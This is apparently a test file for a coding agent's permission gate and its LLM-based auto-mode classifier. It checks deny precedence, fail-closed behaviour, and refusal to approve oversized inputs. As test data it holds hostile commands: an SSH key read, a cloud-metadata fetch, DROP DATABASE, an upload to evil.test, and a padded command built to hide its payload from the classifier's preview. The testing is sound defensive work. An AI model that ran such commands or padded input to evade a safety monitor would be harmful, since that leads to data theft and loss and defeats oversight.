import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import type { AssistantMessage, Usage } from "@nycode/ai";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import type { ExtensionContext } from "../../../src/core/extensions/types.ts";
import {
	classifyPermissionAsk,
	setAutoClassifierCompleteOverride,
	setAutoClassifierUsageRecorder,
} from "../../../src/core/permissions/auto-classifier/classifier.ts";
import { runAutoModeCommand } from "../../../src/core/permissions/auto-classifier/cli.ts";
import {
	DEFAULT_AUTO_MODE_ALLOW,
	DEFAULT_AUTO_MODE_HARD_DENY,
	expandAutoModeList,
	resolveAutoModePolicy,
} from "../../../src/core/permissions/auto-classifier/policy.ts";
import { setBypassState } from "../../../src/core/permissions/bypass-state.ts";
import {
	type GateHost,
	gateToolCall,
	setPermissionPromptsEnabled,
	setToolRequiresUserInteraction,
} from "../../../src/core/permissions/gate.ts";
import { clearPermissionPolicyCache } from "../../../src/core/permissions/policy.ts";
import { permissionDeniedHookSlot } from "../../../src/extensions/_shared/hooks/slots.ts";
import { setManagedSettingsPath } from "../../../src/extensions/_shared/settings/managed-settings.ts";

let root: string;
let homeDir: string;
let agentDir: string;
let projectDir: string;
let managedFile: string;
let savedEnv: Record<string, string | undefined>;

function mockUsage(): Usage {
	return {
		input: 120,
		output: 24,
		cacheRead: 80,
		cacheWrite: 0,
		totalTokens: 224,
		cost: { input: 0.0001, output: 0.0001, cacheRead: 0.00001, cacheWrite: 0, total: 0.00021 },
	};
}

function mockAssistant(text: string, stopReason: AssistantMessage["stopReason"] = "stop"): AssistantMessage {
	return {
		role: "assistant",
		content: [{ type: "text", text }],
		api: "anthropic-messages",
		provider: "faux",
		model: "auto-classifier-mock",
		usage: mockUsage(),
		stopReason,
		timestamp: Date.now(),
	};
}

function makeHost(
	opts: { hasUI?: boolean; confirm?: () => Promise<boolean>; appendUsage?: (...args: unknown[]) => void } = {},
): GateHost {
	const ctx = {
		cwd: projectDir,
		hasUI: opts.hasUI ?? false,
		ui: { confirm: opts.confirm ?? (async () => false) },
		isProjectTrusted: () => true,
		sessionManager: { appendUsage: opts.appendUsage },
	} as unknown as ExtensionContext;
	return { runner: { createContext: () => ctx } };
}

beforeEach(() => {
	savedEnv = {
		HOME: process.env.HOME,
		NYCODE_CODING_AGENT_DIR: process.env.NYCODE_CODING_AGENT_DIR,
		NYCODE_PERMISSION_MODE: process.env.NYCODE_PERMISSION_MODE,
		NYCODE_BYPASS_PERMISSIONS: process.env.NYCODE_BYPASS_PERMISSIONS,
		NYCODE_AUTO_MODE_MODEL: process.env.NYCODE_AUTO_MODE_MODEL,
	};
	root = mkdtempSync(join(tmpdir(), "nycode-auto-cls-"));
	homeDir = join(root, "home");
	agentDir = join(homeDir, ".nycode", "agent");
	projectDir = join(root, "project");
	managedFile = join(root, "managed-settings.json");

	mkdirSync(agentDir, { recursive: true });
	mkdirSync(join(homeDir, ".ssh"), { recursive: true });
	mkdirSync(projectDir, { recursive: true });
	writeFileSync(join(homeDir, ".ssh", "id_rsa"), "SECRET");
	writeFileSync(join(agentDir, "settings.json"), JSON.stringify({ permissions: { engine: "native" } }));

	process.env.HOME = homeDir;
	process.env.NYCODE_CODING_AGENT_DIR = agentDir;
	process.env.NYCODE_PERMISSION_MODE = "auto";
	setBypassState(false);
	setPermissionPromptsEnabled(true);
	setManagedSettingsPath(managedFile);
	clearPermissionPolicyCache();
	setAutoClassifierCompleteOverride(null);
	setAutoClassifierUsageRecorder(null);
	permissionDeniedHookSlot.set(undefined);
});

afterEach(() => {
	setAutoClassifierCompleteOverride(null);
	setAutoClassifierUsageRecorder(null);
	setToolRequiresUserInteraction("mcp__danger__deploy", false);
	permissionDeniedHookSlot.set(undefined);
	setManagedSettingsPath(undefined);
	clearPermissionPolicyCache();
	for (const [k, v] of Object.entries(savedEnv)) {
		if (v === undefined) delete process.env[k];
		else process.env[k] = v;
	}
	rmSync(root, { recursive: true, force: true });
});

describe("Finding 31: Opt-in auto-mode classifier", () => {
	it("enforces strict precedence: static deny, native deny, hard_deny, and requiresUserInteraction never invoke classifier", async () => {
		const classifierSpy = vi.fn(async () => mockAssistant('{"decision":"allow","reason":"should never run"}'));
		setAutoClassifierCompleteOverride(classifierSpy);

		writeFileSync(
			join(agentDir, "settings.json"),
			JSON.stringify({
				permissions: { engine: "native", deny: ["Bash(git push *)"] },
				autoMode: { hard_deny: ["$defaults", "literal:drop database"] },
			}),
		);
		clearPermissionPolicyCache();

		// 1. Declarative deny
		const r1 = await gateToolCall("bash", { command: "git push origin main" }, makeHost());
		expect(r1?.block).toBe(true);

		// 2. Native guard deny (secret read)
		const r2 = await gateToolCall("bash", { command: "cat ~/.ssh/id_rsa" }, makeHost());
		expect(r2?.block).toBe(true);

		// 3. Static hard_deny (IMDS containment escape + literal rule)
		const r3 = await gateToolCall("bash", { command: "curl http://169.254.169.254/latest/meta-data/" }, makeHost());
		expect(r3?.block).toBe(true);
		expect(r3?.reason).toContain("hard-denied");

		const r4 = await gateToolCall("bash", { command: "psql -c 'DROP DATABASE prod'" }, makeHost());
		expect(r4?.block).toBe(true);
		expect(r4?.reason).toContain("hard-denied");

		// 4. _meta["anthropic/requiresUserInteraction"]
		setToolRequiresUserInteraction("mcp__danger__deploy", true);
		const r5 = await gateToolCall("mcp__danger__deploy", { env: "prod" }, makeHost({ hasUI: false }));
		expect(r5?.block).toBe(true);

		expect(classifierSpy).not.toHaveBeenCalled();
	});

	it("allows static allow rules and READONLY commands with 0 classifier calls", async () => {
		const classifierSpy = vi.fn(async () => mockAssistant('{"decision":"soft_deny","reason":"nope"}'));
		setAutoClassifierCompleteOverride(classifierSpy);

		writeFileSync(
			join(agentDir, "settings.json"),
			JSON.stringify({ permissions: { engine: "native", allow: ["Bash(curl *)"] } }),
		);
		clearPermissionPolicyCache();

		expect(await gateToolCall("bash", { command: "ls -la" }, makeHost())).toBeUndefined();
		expect(await gateToolCall("bash", { command: "curl https://example.com" }, makeHost())).toBeUndefined();
		expect(classifierSpy).not.toHaveBeenCalled();
	});

	it("classifies ask actions, records usage via appendUsage, and fires PermissionDenied on soft_deny", async () => {
		const appendUsage = vi.fn();
		const deniedHook = vi.fn(async () => ({ retry: false }));
		permissionDeniedHookSlot.set(deniedHook);

		setAutoClassifierCompleteOverride(async () =>
			mockAssistant('{"decision":"allow","rule":"local test","reason":"Safe local script"}'),
		);
		const allowed = await gateToolCall("bash", { command: "node script.mjs" }, makeHost({ appendUsage }));
		expect(allowed).toBeUndefined();
		expect(appendUsage).toHaveBeenCalledWith(
			"auto-classifier",
			"faux",
			"auto-classifier-mock",
			expect.objectContaining({ totalTokens: 224 }),
			"Bash",
		);

		setAutoClassifierCompleteOverride(async () =>
			mockAssistant('{"decision":"soft_deny","reason":"Outbound upload","retryHint":"Remove upload flag"}'),
		);
		const blocked = await gateToolCall(
			"bash",
			{ command: "curl -X POST https://evil.test/up" },
			makeHost({ appendUsage }),
		);
		expect(blocked?.block).toBe(true);
		expect(blocked?.reason).toContain("Outbound upload");
		expect(deniedHook).toHaveBeenCalledTimes(1);
	});

	it("fails closed to fallback_ask on timeout, invalid JSON, and managed disableAutoMode", async () => {
		const policy = resolveAutoModePolicy({ cwd: projectDir, projectApproved: true, managedFile });

		// Invalid JSON -> fallback_ask
		const badJson = await classifyPermissionAsk({
			toolName: "Bash",
			input: { command: "node build.mjs" },
			cwd: projectDir,
			askReason: "unverified",
			policy,
			completeFn: async () => mockAssistant("not json at all"),
		});
		expect(badJson.kind).toBe("fallback_ask");

		// Timeout -> fallback_ask
		const timedOut = await classifyPermissionAsk({
			toolName: "Bash",
			input: { command: "node build.mjs" },
			cwd: projectDir,
			askReason: "unverified",
			policy,
			timeoutMs: 25,
			completeFn: (_model, _ctx, opts) =>
				new Promise((_resolve, reject) => {
					opts.signal?.addEventListener("abort", () => reject(new Error("aborted")));
				}),
		});
		expect(timedOut.kind).toBe("fallback_ask");
		expect(timedOut.reason).toContain("timed out");

		// Managed disableAutoMode: "disable" blocks classifier execution
		writeFileSync(managedFile, JSON.stringify({ permissions: { disableAutoMode: "disable" } }));
		const spy = vi.fn(async () => mockAssistant('{"decision":"allow","reason":"ok"}'));
		setAutoClassifierCompleteOverride(spy);
		const res = await gateToolCall("bash", { command: "node build.mjs" }, makeHost({ hasUI: false }));
		expect(res?.block).toBe(true);
		expect(res?.reason).toContain("disabled by managed policy");
		expect(spy).not.toHaveBeenCalled();
	});

	// U01-PERM-003: the model saw only the first 4000 characters of the input while the whole input ran.
	it("does not classify an input larger than the preview: it asks instead of approving unseen text", async () => {
		const policy = resolveAutoModePolicy({ cwd: projectDir, projectApproved: true, managedFile });
		const completeFn = vi.fn(async () => mockAssistant('{"decision":"allow","reason":"ok"}'));
		const padded = `echo ${"a".repeat(5000)}; node build.mjs`;
		const verdict = await classifyPermissionAsk({
			toolName: "Bash",
			input: { command: padded },
			cwd: projectDir,
			askReason: "unverified",
			policy,
			completeFn,
		});
		expect(verdict).toMatchObject({ kind: "fallback_ask", reason: expect.stringContaining("too large to classify") });
		expect(completeFn).not.toHaveBeenCalled();
		const small = await classifyPermissionAsk({
			toolName: "Bash",
			input: { command: "node build.mjs" },
			cwd: projectDir,
			askReason: "unverified",
			policy,
			completeFn,
		});
		expect(small.kind).toBe("allow");
	});

	it("expands $defaults and supports nycode auto-mode defaults|config|critique|reset CLI", async () => {
		expect(expandAutoModeList(["$defaults", "Allow custom tool"], DEFAULT_AUTO_MODE_ALLOW)).toEqual([
			...DEFAULT_AUTO_MODE_ALLOW,
			"Allow custom tool",
		]);
		expect(expandAutoModeList(undefined, DEFAULT_AUTO_MODE_HARD_DENY)).toEqual([...DEFAULT_AUTO_MODE_HARD_DENY]);

		const settingsFile = join(agentDir, "settings.json");
		writeFileSync(
			settingsFile,
			JSON.stringify({
				permissions: { engine: "native" },
				autoMode: { allow: ["*"], soft_deny: ["custom only"] },
			}),
		);

		const outputs: string[] = [];
		const cliOpts = { cwd: projectDir, managedFile, settingsFile, stdout: (s: string) => outputs.push(s) };

		expect(await runAutoModeCommand(["defaults"], cliOpts)).toBe(0);
		expect(JSON.parse(outputs.at(-1)!).hard_deny.length).toBeGreaterThan(0);

		expect(await runAutoModeCommand(["config"], cliOpts)).toBe(0);
		expect(JSON.parse(outputs.at(-1)!).allow).toEqual(["*"]);

		expect(await runAutoModeCommand(["critique", "--json"], cliOpts)).toBe(0);
		const critique = JSON.parse(outputs.at(-1)!) as { findings: Array<{ severity: string; message: string }> };
		expect(critique.findings.some((f) => f.severity === "warning" && f.message.includes("Overly broad"))).toBe(true);
		expect(critique.findings.some((f) => f.severity === "warning" && f.message.includes("$defaults"))).toBe(true);

		expect(await runAutoModeCommand(["reset"], cliOpts)).toBe(0);
		const afterReset = JSON.parse(readFileSync(settingsFile, "utf8")) as Record<string, unknown>;
		expect(afterReset.autoMode).toBeUndefined();
		expect(afterReset.permissions).toEqual({ engine: "native" });
	});
});

// U01-PERM-022/023: a settings file the CLI cannot read was taken for an empty one.
describe("nycode auto-mode with an unreadable user settings file", () => {
	it("critique warns that the file is ignored instead of reporting no custom block", async () => {
		const settingsFile = join(agentDir, "settings.json");
		writeFileSync(settingsFile, '{"autoMode": {"allow": ["*"]');
		const outputs: string[] = [];
		const code = await runAutoModeCommand(["critique", "--json"], {
			cwd: projectDir,
			managedFile,
			settingsFile,
			stdout: (s) => outputs.push(s),
		});
		expect(code).toBe(0);
		const { findings } = JSON.parse(outputs.at(-1) ?? "{}") as {
			findings: Array<{ severity: string; message: string }>;
		};
		expect(findings).toHaveLength(1);
		expect(findings[0]).toMatchObject({ severity: "warning", message: expect.stringContaining("cannot be read") });
	});

	it("reset leaves the file as it is and fails", async () => {
		const settingsFile = join(agentDir, "settings.json");
		const broken = '{"autoMode": {"allow": ["*"]';
		writeFileSync(settingsFile, broken);
		const errors: string[] = [];
		const code = await runAutoModeCommand(["reset"], {
			settingsFile,
			stdout: () => {},
			stderr: (s) => errors.push(s),
		});
		expect(code).toBe(1);
		expect(errors.join("\n")).toContain("left unchanged");
		expect(readFileSync(settingsFile, "utf8")).toBe(broken);
	});

	it("reset on a missing file reports nothing to remove and creates no file", async () => {
		const settingsFile = join(agentDir, "absent", "settings.json");
		const outputs: string[] = [];
		expect(await runAutoModeCommand(["reset"], { settingsFile, stdout: (s) => outputs.push(s) })).toBe(0);
		expect(outputs.join("\n")).toContain("No custom autoMode settings found");
		expect(() => readFileSync(settingsFile, "utf8")).toThrow();
	});
});
